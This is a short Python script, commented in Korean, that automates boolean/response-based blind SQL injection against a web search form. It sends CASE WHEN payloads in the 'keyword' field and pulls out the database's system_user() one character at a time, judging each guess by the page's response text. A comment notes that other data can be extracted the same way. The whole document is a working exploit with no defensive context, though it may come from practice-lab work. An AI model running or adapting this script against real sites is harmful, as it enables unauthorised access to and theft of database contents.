# case when을 활용한 response_blind_sqli 자동화

import requests
import string
import sys


if len(sys.argv) != 2:
  print("=" * 65)
  print("[-] 아래 형태로 실행해주세요")
  print(f"    python {sys.argv[0]} <target_url>")
  print("=" * 65)
  sys.exit(1)
  

url = sys.argv[1]
user_info = ""

for i in range(1, 15):
  char_set = string.ascii_letters + string.digits + "@._-%"
  
  for alb in char_set:
    # 여기선 계정 정보를 하는 거지만 system_user()말고 원하는 정보 추출, 그리고 둘 중 아무거나 사용해도 동일
    payload = f"' and 1=(case when substr(system_user(), {i}, 1) = '{alb}' then 1 else (select 1 union select 2) end) #"
    # payload = f"' and 1=(case when substr(system_user(), 1, {i}) = '{user_info}{alb}' then 1 else (select 1 union select 2) end) #"
    data = {"search_type": "all", "keyword": payload}
    
    response = requests.post(url, data=data)
    
    if "Posts does not exist." in response.text:
      user_info += alb
      print(f"[*] 유저정보 {i}번째 자리 출력: {user_info}")
      break

print("=" * 65)
print(f"[+] 유저 정보 ===> {user_info}")
print("=" * 65)
